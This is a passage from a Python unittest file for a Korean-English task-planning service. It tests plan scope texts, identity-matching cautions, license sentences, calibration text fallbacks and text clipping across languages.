        type(self).n += 1
        tid = f"task_plan8_hint_{self.n}"
        cond = {"op": "condition", "condition_id": "p"}
        task = {"spec_version": "efantas.task/v0", "task_id": tid, "request": KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.1"], "action": "find",
                "inputs": [{"input_id": self.inp["input_id"], "kind": "image"}],
                "roles": [{"role_id": "car", "concept": KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.2"]}, {"role_id": "plate", "concept": KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.3"], "parent_role_id": "car"}],
                "conditions": [{"condition_id": "p", "role_id": "plate", "kind": "text", "operator": "contains", "value": "7"}],
                "match": {"semantics": "strict", "expr": cond},
                "output": {"kind": "answer", "evidence": ["crop", "text"], "role_id": "car"}, "constraints": {}}
        sha = self.svc.put_task(task)["task_sha256"]
        hint = {"kind": "maybe_in_text_condition", "condition_id": "p", "role_id": "plate", "concept": KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.4"], "operator": "contains", "value": "7", "task_sha256": sha}
        plain_ko = KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.5"]
        nosha = {k: v for k, v in hint.items() if k != "task_sha256"}
        cases = (("held", [None, hint]), ("other_value", [None, dict(hint, value="8")]), ("other_task", [None, dict(hint, task_sha256="0" * 64)]),
                 ("unknown_kind", [None, dict(hint, kind="x")]), ("other_id", [None, dict(hint, condition_id="q")]),
                 ("other_operator", [None, dict(hint, operator="equals")]), ("no_sha", [None, nosha]), ("other_concept", [None, dict(hint, concept=KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.6"])]),
                 ("short_list", [hint]), ("long_list", [None, hint, None]), ("shifted", [hint, None]), ("not_a_list", hint))
        held_plan = None
        for name, hs in cases:
            self.svc.store.put_task_note(tid, {"unexpressed": [KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.7"], KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.8"]], "unexpressed_hints": hs})
            with _Device(self.root, ready=False):
                made = self.svc.make_plan(tid)
            plan = made["plan"]
            self.assertIsNotNone(plan, name)
            scope = plan["quality"]["scope"]
            if name != "held":
                self.assertTrue(scope.startswith(plain_ko), (name, scope[:120]))
                continue
            self.assertTrue(scope.startswith(KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.9"]), scope[:240])
            en = self.in_lang("en", lambda: self.svc.shown_plan(self.svc.get_plan(plan["plan_id"], plan["plan_revision"])))["plan"]["quality"]["scope"]
            self.assertTrue(en.startswith(KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.10"]), en[:300])
            held_plan = plan
        p = {"condition_id": "p", "operator": "contains", "value": "7", "case_sensitive": False}
        self.assertEqual([n for n in held_plan["nodes"] if n["block"] == "predicate.text"][0]["params"]["conditions"], [p])   # the plan shape this test relies on
        tid_not = f"{tid}_not"                                                                # a condition under a 'not' — even with a hint in the memo, it does not say 'it is specified'
        sha_not = self.svc.put_task(dict(task, task_id=tid_not, match={"semantics": "strict", "expr": {"op": "not", "arg": cond}}))["task_sha256"]
        self.svc.store.put_task_note(tid_not, {"unexpressed": [KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.11"], KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.12"]], "unexpressed_hints": [None, dict(hint, task_sha256=sha_not)]})
        with _Device(self.root, ready=False):
            made_not = self.svc.make_plan(tid_not)
        if made_not["plan"] is not None:
            self.assertTrue(made_not["plan"]["quality"]["scope"].startswith(plain_ko), made_not["plan"]["quality"]["scope"][:120])
        data = {"items": [{"kind": "count", "role_id": "car", "scope": "frame", "value": 3}]}
        det = {"node_id": "det", "block": "detect", "params": {"score_min": 0.5}}
        ptxt = {"node_id": "ptxt", "block": "predicate.text", "params": {"conditions": [p]}}
        match = {"node_id": "match", "block": "match.parent", "params": {"match": task["match"]}}
        rplan = {"task_sha256": sha, "nodes": [det, ptxt, match]}
        body = TaskService._summary(task, data, rplan, None)
        note = {"unexpressed": [KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.13"], KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.14"]], "unexpressed_hints": [None, hint]}
        m = TaskService._note_summary(note, task, data, rplan, None)
        self.assertEqual(i18n.source_text(m), KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.15"] + body)
        self.assertTrue(m.text("en").startswith(KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.16"]), m.text("en"))
        only = TaskService._note_summary({"unexpressed": [KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.17"]], "unexpressed_hints": [hint]}, task, data, rplan, None)
        self.assertEqual(i18n.source_text(only), KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.18"] + body)
        not_match = dict(match, params={"match": {"semantics": "strict", "expr": {"op": "not", "arg": cond}}})
        from tasks import planner
        self.assertTrue(planner.text_condition_in_plan(rplan, hint))                          # each plan-side check one by one (separate from rebuilding the memo — both are enforced)
        for bad in (dict(hint, operator="equals"), dict(hint, value="8"), dict(hint, condition_id="q"), dict(hint, kind="x"), nosha, dict(hint, task_sha256=None)):
            self.assertFalse(planner.text_condition_in_plan(rplan, bad), bad)
        for nodes in ([det, ptxt], [det, ptxt, not_match], [det, match]):
            self.assertFalse(planner.text_condition_in_plan({**rplan, "nodes": nodes}, hint), nodes)
        for broken in ({**rplan, "nodes": [det]}, {**rplan, "task_sha256": "0" * 64}, None, {**rplan, "nodes": [det, ptxt, not_match]},
                       {**rplan, "nodes": [det, ptxt]}):                                   # if the plan lacks that condition · it is another task · it is under a 'not' · there is no verdict expression: as before
            self.assertEqual(i18n.source_text(TaskService._note_summary(note, task, data, broken, None)),
                             TaskService._not_reflected([KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.19"], KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.20"]]) + TaskService._summary(task, data, broken, None))
        for name, hs in cases[1:]:                                                          # if the memo's hint is broken, the answer is as before too
            self.assertEqual(i18n.source_text(TaskService._note_summary({**note, "unexpressed_hints": hs}, task, data, rplan, None)),
                             TaskService._not_reflected([KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.21"], KO["PlanSentencesFollowTheRequestLanguage.test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer.22"]]) + body, name)

    def test_old_plans_and_damaged_side_files_keep_the_stored_text_and_have_no_facts(self):
        with _Device(self.root, ready=False):
            pid = self.svc.make_plan(self.task())["plan"]["plan_id"]
        stored, _ = self.svc.store.get_plan(pid, 1)
        side = self.svc.store.plan_dir(pid) / "r1.side.json"
        good = side.read_text(encoding="utf-8")
        wrong_src = {"messages": {"quality.scope": {"msg": {"id": "plan.scope.unmeasured"}, "src": "0" * 16}}, "facts": {"excluded_references": True}}
        try:
            for broken in (None, "{", "[]", json.dumps({"messages": [], "facts": []}), json.dumps(wrong_src), json.dumps({"facts": {"excluded_references": -1}})):
                if broken is None:
                    side.unlink()
                else:
                    side.write_text(broken, encoding="utf-8")
                got = self.in_lang("en", lambda: self.svc.shown_plan(self.svc.get_plan(pid)))
                self.assertEqual(got["plan"], stored, broken)                   # an old plan · broken side file — the written source text as is
                self.assertEqual(got["plan_facts"], {"plan_id": pid, "plan_revision": 1}, broken)   # no record — distinguished from 0
        finally:
            side.write_text(good, encoding="utf-8")
        self.assertEqual(self.svc._plan_facts(pid, 1)["excluded_references"], 0)
        self.assertEqual(self.svc._plan_facts(pid, "1"), {"plan_id": pid, "plan_revision": "1"})     # a value that is not a revision number (integer) is not used to look up the side file — 'r1' is not read
        self.assertEqual(self.svc._plan_facts(pid, True), {"plan_id": pid, "plan_revision": True})

    def test_a_side_file_that_cannot_be_written_leaves_the_plan_in_korean(self):
        old = self.svc.store.put_plan_side

        def boom(*a, **k):
            raise OSError("disk full")
        self.svc.store.put_plan_side = boom
        try:
            with _Device(self.root, ready=False):
                made = self.in_lang("en", lambda: self.svc.shown_plan(self.svc.make_plan(self.task())))
        finally:
            self.svc.store.put_plan_side = old
        stored, sha = self.svc.store.get_plan(made["plan"]["plan_id"], 1)
        self.assertEqual((made["plan"], made["plan_sha256"], made["plan_facts"].get("excluded_references")), (stored, sha, None))

    def test_a_plan_that_is_not_ready_is_refused_with_its_reasons_in_the_request_language(self):
        import re
        from tasks.service import ServiceError
        with _Device(self.root, ready=False):
            plan = self.svc.make_plan(self.task())["plan"]
        for lang, korean in (("en", False), ("ko", True), (None, True)):
            def start(c=f"cmd_plan8_{lang}"):
                return self.svc.start_run(plan["plan_id"], 1, c)
            with self.assertRaises(ServiceError) as cm:
                self.in_lang(lang, start) if lang else start()
            rd = cm.exception.details["readiness"]
            self.assertEqual((cm.exception.code, rd["state"]), ("plan_not_ready", "needs_setup"))
            self.assertEqual(bool(re.search(self.HANGUL, rd["reasons"][0]["message"] + rd["alternatives"][0])), korean, lang)
        self.assertEqual(self.svc.store.get_plan(plan["plan_id"], 1)[0]["readiness"], plan["readiness"])

    def test_a_run_reads_the_scope_it_copied_from_its_plan_in_the_request_language(self):
        with _Device(self.root, ready=True):
            made = self.svc.make_plan(self.task())
            self.assertEqual(made["plan"]["readiness"]["state"], "ready")
            run, dup = self.svc.start_run(made["plan"]["plan_id"], 1, "cmd_plan8_run")
        stored = self.svc.store.get_run(run["run_id"])
        self.assertEqual((dup, stored["quality"]), (False, made["plan"]["quality"]))            # copied into the run record as source text as is
        self.assertEqual(sorted(self.svc.store.get_run_msgs(run["run_id"])), ["quality.scope"])   # its ids and values go to the run's side file
        en = self.in_lang("en", lambda: self.svc.shown_run(self.svc.get_run(run["run_id"])))
        self.assertTrue(en["quality"]["scope"].startswith("There is no evidence yet of how accurately this plan (detector hf:PekingU/rtdetr_r18vd_coco_o365, score ≥ 0.5)"),
                        en["quality"]["scope"])
        self.assertEqual(self.svc.shown_run(stored)["quality"], stored["quality"])

    def test_a_live_identity_plan_records_how_many_collected_references_were_left_out(self):
        from tasks import planner
        cam = {"input_id": "in_cam8", "kind": "camera", "session_id": "sess_cam8", "name": "Front door", "probe": {"decodable": True, "fps": 15.0}}
        cond = {"condition_id": "i1", "role_id": "o", "kind": "attribute", "attribute": "identity", "operator": "equals", "value": "person_0123456789ab"}
        task = {"spec_version": "efantas.task/v0", "task_id": "t", "request": "r", "action": "find", "inputs": [{"input_id": "in_cam8", "kind": "camera"}],
                "roles": [{"role_id": "o", "concept": "person"}], "conditions": [cond], "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "o"},
                "constraints": {}, "match": {"semantics": "strict", "expr": {"op": "condition", "condition_id": "i1"}}}
        for n in (2, 0):
            res = (lambda v, live=False, n=n: {"person_id": "person_0123456789ab", "references": [{"ref_id": "ref_0123456789ab", "image_sha256": "33" * 32}],
                                              "collected_excluded": n if live else 0, "models_ready": True})
            side = {}
            with _Device(self.root, ready=True):
                plan, _ = planner.build(json.loads(json.dumps(task)), "0" * 64, cam, "plan_x", 1, resolve_identity=res, side=side)
            self.assertEqual(side["facts"], {"excluded_references": n})
            ko = plan["quality"]["scope"]
            en = i18n.show(plan, side=side["messages"], lang="en")["quality"]["scope"]
            self.assertEqual((KO["PlanSentencesFollowTheRequestLanguage.test_a_live_identity_plan_records_how_many_collected_references_were_left_out.1"] in ko, "2 reference(s) collected from the internet were not used" in en), (n == 2, n == 2))
        photo_side = {}
        with _Device(self.root, ready=False):
            planner.build(json.loads(json.dumps({**task, "inputs": [{"input_id": self.inp["input_id"], "kind": "image"}]})), "0" * 64, self.inp, "plan_y", 1,
                          resolve_identity=res, side=photo_side)
        self.assertEqual(photo_side["facts"], {"excluded_references": 0})              # a photo is not live — no exclusions
        self.svc.store.put_plan_side("plan_facts8", 3, {"messages": {}, "facts": {"excluded_references": 3}})
        self.assertEqual(self.svc._plan_facts("plan_facts8", 3), {"plan_id": "plan_facts8", "plan_revision": 3, "excluded_references": 3})

    def test_license_sentences_read_as_before_and_translate(self):
        import re
        from tasks import device, identity, model_library
        with _Device(self.root, ready=True):
            det, mt, pd, od = device.detector(), device.matcher(), device.plate_detector(), device.open_detector()
            pairs = [("detector", device.license_entry(det), device.license_entry(det, msgs=True)), ("plate", device.plate_license(pd), device.plate_license(pd, msgs=True)),
                     ("text", device.text_license(), device.text_license(msgs=True)), ("ocr", device.ocr_license(), device.ocr_license(msgs=True)),
                     ("reid", device.reid_license(), device.reid_license(msgs=True)), ("matcher", device.matcher_license(mt), device.matcher_license(mt, msgs=True)),
                     ("open", device.open_license(od), device.open_license(od, msgs=True)), ("verifier", device.verifier_license(device.verifier()),
                                                                                             device.verifier_license(device.verifier(), msgs=True)),
                     ("identity", identity.license_entries(), identity.license_entries(msgs=True))]
        sha = "ab" * 32
        recs = [{"card_id": "hf:x/y", "hf_id": "x/y", "revision": "r", "runtime": "onnxruntime", "license": "agpl-3.0", "license_tag": "agpl-3.0", "sha256": sha,
                 "onnx": {"meta": {"license": "AGPL-3.0 https://ultralytics.com/license {x}"}}, "installed_at": "2026-10-16T00:00:00Z"},
                {"card_id": "hf:x/z", "hf_id": "x/z", "revision": "r", "runtime": "onnxruntime", "license": None, "license_tag": None, "sha256": sha, "onnx": {"meta": {}}},
                {"card_id": "file:" + sha[:16], "revision": "r", "runtime": "onnxruntime", "license": "mit", "sha256": sha,
                 "onnx": {"meta": {"license": "MIT License (https://opensource.org/licenses/MIT)"}}},
                {"card_id": "hf:t/r", "hf_id": "t/r", "revision": "r", "license": "apache-2.0"}, {"card_id": "hf:t/s", "hf_id": "t/s", "revision": "r", "license": None}]
        pairs += [(f"library{i}", model_library.license_entry(r), model_library.license_entry(r, msgs=True)) for i, r in enumerate(recs)]
        for name, plain, msgs in pairs:
            self.assertEqual(i18n.resolve_source(msgs), plain, name)              # the source text is the same as in the original code (both live responses · plans)
            self.assertFalse(_has_msg(plain), name)                             # live responses such as the capability list · model list stay text only, as now
            self.assertTrue(_has_msg(msgs), name)
            self.assertEqual(re.findall(self.HANGUL, json.dumps(i18n.resolve(msgs, "en"), ensure_ascii=False)), [], name)
        got = device.license_entry(det, msgs=True)["obligations"]
        self.assertIsNot(got, device.LICENSE_TABLE[det["license_tag"]][1])       # the list put into the plan is a new list (the table is not modified)

    def test_fixed_texts_are_the_same_as_the_tables_they_come_from(self):
        from tasks import device, identity, langdata, planner
        for tag, (_, obl) in device.LICENSE_TABLE.items():                 # the table holds sentence ids; the plain list is their text in the server's language
            self.assertEqual([x for x in obl if not all(f"license.obligation.{x}" in i18n.catalog(lg)["messages"] for lg in ("ko", "en"))], [], tag)
            self.assertEqual(device.obligations(tag), [i18n.t(f"license.obligation.{x}", lang="ko") for x in obl], tag)
        for kind in ("detector", "recognizer"):
            self.assertEqual(i18n.t(f"license.face.{kind}.training_data", lang="en"), identity.MODELS[kind]["training_data"])   # the table holds the English source
        for code, text in langdata.load("ko", "legacy")["label_map_basis"].items():      # the Korean text records carry for a basis is the Korean sentence of its id
            if code == "single_class":                                    # shown as a formal sentence; records keep (and are matched by) the older text in the legacy table
                self.assertTrue(i18n.t(f"plan.scope.basis.{code}", lang="ko").strip())
                continue
            self.assertEqual(i18n.t(f"plan.scope.basis.{code}", lang="ko"), text)
        for code, text in langdata.load("ko", "legacy")["quality"].items():
            self.assertEqual(i18n.t(f"model.quality.{code}", lang="ko"), text)
        cal = identity.calibration()
        texts = [k for k in (cal.get("metrics") or {}) if k.endswith("_text")]
        self.assertTrue(texts)
        import re
        for k in texts:                                                     # the file holds the English text and the values the sentences are built from
            v = (cal.get("metrics_text_values") or {}).get(k)
            self.assertIsInstance(v, dict, k)                              # every measurement text has its values (otherwise Korean readers get the English text)
            self.assertNotRegex(cal["metrics"][k], self.HANGUL, k)
            nums = lambda t: sorted(re.findall(r"\d[\d,.]*%?", t))           # noqa: E731 — if a re-measurement updates only the values, the English text goes stale
            got = planner._rate_text(cal["metrics"], cal["metrics_text_values"], k)
            self.assertEqual(nums(i18n.text_of(got, "en")), nums(cal["metrics"][k]), k)
            self.assertEqual(i18n.text_of(got, "en"), cal["metrics"][k], k)
        self.assertEqual(planner.TEXT_NOTE, i18n.t("plan.scope.text_reading", lang="ko"))

    def test_odd_calibration_values_fall_back_to_the_files_text(self):
        """A hand-edited calibration file with odd values: the plan keeps the file's text instead of failing or rounding."""
        from tasks import planner
        m, k = {"far_at_true_min_text": "E"}, "far_at_true_min_text"
        for v in ({"count": float("inf"), "pairs": 3000, "bound": 0.001}, {"count": True, "pairs": 3000, "bound": 0.001}, {"count": 1.7, "pairs": 3000, "bound": 0.001},
                  {"count": 0, "pairs": 3000, "bound": float("nan")}, {"count": 0, "pairs": -1, "bound": 0.001}, {"count": 0, "pairs": 3000, "bound": 2}, "x", None):
            with self.subTest(v=v):
                self.assertEqual(planner._rate_text(m, {k: v}, k), "E")
        self.assertEqual(i18n.text_of(planner._rate_text(m, {k: {"count": 0, "pairs": 3000, "bound": 0.001}}, k), "en"), "0 of 3,000 pairs (0.1% or less given the sample size)")

    def test_compositions_read_as_before(self):
        """The same text as the original f-strings — down to spaces · order · cuts (a small version of the 2,940-case comparison with HEAD)"""
        from tasks import identity, langdata, planner
        single = langdata.load("ko", "legacy")["label_map_basis"]["single_class"]

        def old_xnote(xd):
            if xd.get("label_map_basis") == single:                     # the single-class basis is shown as a formal sentence; records keep the older text
                xd = {**xd, "label_map_basis": i18n.t("plan.scope.basis.single_class", lang="ko")}
            lic = xd.get("license") or KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.1"]
            pairs = [f"{str(k)[:40]}→{str(v)[:40]}" for k, v in (xd.get("label_map") or {}).items()]
            shown = ", ".join(pairs[:8]) + (f"{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.2']}{len(pairs) - 8}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.3']}" if len(pairs) > 8 else "")
            return (f"{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.4']}{str(xd['card_id'])[:120]}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.5']}{str(lic)[:40]}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.6']}{shown}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.7']}{str(xd.get('label_map_basis', KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.8']))[:120]}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_xnote.9']}")
        lm = {f"c{i}": f"thing {i}" for i in range(11)}
        for xd in ({"card_id": "hf:a/b", "license": "mit", "label_map": {"a": "b"}, "label_map_basis": KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.1"]}, {"card_id": "x" * 200, "label_map": lm},
                   {"card_id": "c", "license": "", "label_map": {}, "label_map_basis": None}, {"card_id": "c", "license": "l" * 90, "label_map_basis": KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.2"] * 30},
                   {"card_id": "c", "label_map": {"k" * 50: "v" * 50}, "label_map_basis": KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.3"]}):
            self.assertEqual(" " + i18n.source_text(planner._xnote(xd)), old_xnote(xd))
            self.assertNotRegex(planner._xnote(xd).text("en"), self.HANGUL) if not str(xd.get("label_map_basis", "")).startswith(KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.4"]) else None

        def old_identity(q, m):                                         # original text — except that the one sentence 'on the result alone …' was moved to the front
            # (the two measured rates: the Korean that calibration/identity_thresholds.json used to hold — the file now holds English and the numbers)
            note = (f"{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.1']}{identity.TRUE_MIN}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.2']}{identity.FALSE_MAX}). "
                    + (f"{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.3']}{m.get('pairs'):,}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.4']}{identity.TRUE_MIN}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.5']}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.far_before_stage5']}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.6']}{KO['PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.frr_before_stage5']}. " if m else KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.7"])
                    + KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.8"]
                    + KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.9"])
            return (KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.old_identity.10"] + q["scope"] + note)[:4000]
        real = identity.calibration
        try:
            for cal in (real(), {}):
                identity.calibration = lambda c=cal: c
                for scope in (KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.5"], KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.6"] * 3990):
                    got = planner._identity_quality({"confirmed": False, "basis": "none", "scope": scope})
                    self.assertEqual(i18n.source_text(got["scope"]), old_identity({"scope": scope}, cal.get("metrics") or {}))
                    self.assertEqual(got["basis"], "measured" if cal else "none")
                    if cal:                                                 # the plan's metrics: the same texts as before in Korean and English (English = the file's text)
                        for k in ("far_at_true_min_text", "frr_at_true_min_text"):
                            v = got["metrics"]["identity_" + k]
                            self.assertEqual((i18n.text_of(v, "ko"), i18n.text_of(v, "en"), i18n.text_of(v, "ja")),
                                             (KO[f"PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.{k[:3]}_before_stage5"], cal["metrics"][k], cal["metrics"][k]))
                    self.assertTrue(i18n.source_text(got["scope"]).startswith(KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.7"]))   # stays at the front even with a long description
                    if cal and scope == KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.8"]:
                        self.assertNotRegex(got["scope"].text("en").replace(KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.9"], ""), self.HANGUL)
        finally:
            identity.calibration = real
        with _Device(self.root, ready=False):
            made = self.svc.make_plan(self.task())
        plan = {k: v for k, v in made["plan"].items()}
        for parts in ([KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.10"], "", 3, "  ", "{x}"], [KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.11"] * 60] * 9):
            side = {"messages": dict(self.svc.store.get_plan_side(plan["plan_id"], 1)["messages"])}
            norm = [str(x).strip()[:200] for x in parts if str(x).strip()][:8]
            old = (KO["PlanSentencesFollowTheRequestLanguage.test_compositions_read_as_before.12"] + " / ".join(f"'{x}'" for x in norm) + ". " + plan["quality"]["scope"])[:4000]
            out = planner.with_unexpressed(plan, parts, side=side)
            self.assertEqual(out["quality"]["scope"], old)
            self.assertEqual(plan["quality"]["scope"], made["plan"]["quality"]["scope"])     # the received plan is not modified
            en = i18n.show(out, side=side["messages"], lang="en")["quality"]["scope"]
            self.assertTrue(en.startswith("These parts of the request could not be put into the task spec"), en[:80])
            self.assertLessEqual(len(en), 4000)

    def test_only_the_source_is_cut_where_the_old_text_was_cut_and_long_translations_keep_their_end(self):
        """The source text (Korean) is cut at the end with [:n], as in the original code. Other languages are not cut at intermediate spots; if they overflow at the exit (4096), the middle is taken out
        — English is about twice as long as Korean, and cutting at the end dropped the identity notice's 'do not disadvantage anyone on the result alone'."""
        long_m = i18n.Msg("plan.scope.unmeasured")
        body = i18n.joined([long_m] * 200, " ")                                   # source text a bit over 4,000 characters · English longer than that
        ko, en = body.text("ko"), body.text("en")
        self.assertEqual(i18n.source_clip(body, 50).text("ko"), ko[:50])
        self.assertEqual(i18n.source_clip(body, 50).text("en"), en)               # other languages are not cut
        self.assertEqual(i18n.clip(body, 50).text("en"), en[:49].rstrip() + "…")   # the existing cut is unchanged
        self.assertEqual(i18n.source_clip(KO["PlanSentencesFollowTheRequestLanguage.test_only_the_source_is_cut_where_the_old_text_was_cut_and_long_translations_keep_their_end.1"], 2), KO["PlanSentencesFollowTheRequestLanguage.test_only_the_source_is_cut_where_the_old_text_was_cut_and_long_translations_keep_their_end.2"])                   # text (a value) is cut right away
        tail = i18n.Msg("plan.scope.identity_caution")
        rec = {"q": {"scope": ""}}
        side = {}
        i18n.keep(rec, "q.scope", i18n.joined([body, " ", tail], ""), cut=200, side=side, middle=True)
        self.assertEqual(rec["q"]["scope"], (ko + " " + tail.text("ko"))[:200])      # the source text is cut at the end (same as in the original code)
        shown = i18n.show(rec, side=side, lang="en")["q"]["scope"]
        self.assertLessEqual(len(shown), 200)
        self.assertTrue(shown.endswith(tail.text("en")[-60:]) and " … " in shown, shown)   # other languages: keep the end (the caution sentence) and take out the middle
        self.assertEqual(i18n.show(rec, side=side, lang="ko"), rec)
        m = i18n.kept(rec, "q.scope", side=side)
        self.assertEqual((m.id, m.text("ko"), m.text("en")), ("text.source_clip", rec["q"]["scope"], (en + " " + tail.text("en"))))   # also not cut at the end when inserted into another sentence
        self.assertEqual(i18n._cut_middle("abcdefghij", 7, "en"), "ab … ij")
        for n in range(1, 8):                                                     # a short limit is not exceeded either (if the head · tail · ' … ' do not fit, the end is cut)
            self.assertLessEqual(len(i18n._cut_middle("abcdefghij", n, "en")), n)
            self.assertEqual(i18n._cut_middle("abcdefghij", n, "ko"), "abcdefghij"[:n])

    def test_a_long_identity_plan_keeps_the_caution_in_both_languages(self):
        from tasks import contract, planner
        vid = {"input_id": "in_vid8", "kind": "video", "sha256": "22" * 32, "probe": {"decodable": True, "fps": 10.0, "frames": 120, "duration_s": 12.0}}
        conds = [{"condition_id": f"a{i}", "role_id": "o", "kind": "attribute", "attribute": a, "operator": "equals", "value": v}
                 for i, (a, v) in enumerate((("gender", "woman"), ("top.color", "gray"), ("eyewear", "glasses"), ("hair.color", "brown"), ("headwear.type", "beanie"),
                                             ("bag", "backpack"), ("headwear.color", "red"), ("outerwear.material", "fleece")))]
        conds.append({"condition_id": "i1", "role_id": "o", "kind": "attribute", "attribute": "identity", "operator": "equals", "value": "person_0123456789ab"})
        ids = [{"op": "condition", "condition_id": c["condition_id"]} for c in conds]
        task = {"spec_version": "efantas.task/v0", "task_id": "t", "request": "r", "action": "find", "inputs": [{"input_id": "in_vid8", "kind": "video"}],
                "roles": [{"role_id": "o", "concept": "person"}], "conditions": conds, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "o"},
                "constraints": {}, "match": {"semantics": "strict", "expr": {"op": "all", "args": ids}}}
        res = (lambda v, live=False: {"person_id": "person_0123456789ab", "references": [{"ref_id": "ref_0123456789ab", "image_sha256": "33" * 32}],
                                      "collected_excluded": 0, "models_ready": True})
        side = {}
        with _Device(self.root, ready=False):
            plan, _ = planner.build(task, "0" * 64, vid, "plan_long", 1, resolve_identity=res, side=side)
        alone = i18n.show(plan, side=dict(side["messages"]), lang="en")["quality"]["scope"]     # the common case with no uncaptured parts
        self.assertTrue(alone.startswith("Person identification results can be wrong — do not disadvantage anyone on the basis of the result alone"), alone[:120])
        self.assertLessEqual(len(alone), 4096)
        self.assertEqual(side["messages"]["quality.scope"].get("mode"), "middle")
        plan = planner.with_unexpressed(plan, [KO["PlanSentencesFollowTheRequestLanguage.test_a_long_identity_plan_keeps_the_caution_in_both_languages.1"] * 90] * 8, side=side)            # even with long uncaptured parts (they are put at the front)
        en = i18n.show(plan, side=side["messages"], lang="en")
        contract.validate("plan", en)
        scope = en["quality"]["scope"]
        self.assertIn("do not disadvantage anyone on the basis of the result alone", scope)
        self.assertIn("may match a look-alike", scope)                                  # the end (the limits of the measurement data) stays too — the middle is taken out
        self.assertTrue(scope.startswith("These parts of the request could not be put into the task spec"), scope[:80])
        self.assertLessEqual(len(scope), 4096)
        self.assertIn(KO["PlanSentencesFollowTheRequestLanguage.test_a_long_identity_plan_keeps_the_caution_in_both_languages.2"], plan["quality"]["scope"][:2500])   # the source text is near the front (right after the uncaptured parts)

    def test_other_languages_shorten_long_user_values_and_join_notes_as_sentences(self):
        """The source text puts everything in and joins with ' · ', as in the original code. Other languages shorten uncaptured request parts · long free-text values (so they do not push out the server descriptions around them)
